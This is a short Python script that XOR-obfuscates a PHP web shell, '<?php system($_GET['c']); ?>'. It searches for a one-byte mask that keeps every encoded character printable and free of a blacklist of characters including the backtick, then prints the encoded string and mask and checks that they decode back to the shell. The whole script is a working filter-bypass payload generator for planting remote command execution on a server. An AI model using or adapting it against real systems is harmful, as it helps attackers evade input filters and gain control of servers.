def generate_xor_no_backtick(target):
    # Find mask such that target ^ mask has no backticks
    for base in range(65, 127):
        mask = []
        result = []
        valid = True
        
        for c in target:
            m = chr(base)
            r = chr(ord(c) ^ base)
            
            # Check if result char is backtick or other blacklisted char
            if r in '`[*.\\=' or ord(r) < 32 or ord(r) > 126:
                valid = False
                break
            
            mask.append(m)
            result.append(r)
        
        if valid and '`' not in ''.join(result):
            return ''.join(result), ''.join(mask)
    
    return None, None

# Your PHP content
content = "<?php system($_GET['c']); ?>"
result, mask = generate_xor_no_backtick(content)
if result:
    print(f'Content string: "{result}"')
    print(f'Mask string: "{mask}"')
    # Verify
    verify = ''.join(chr(ord(a)^ord(b)) for a,b in zip(result, mask))
    print(f'Verifies to: {verify}')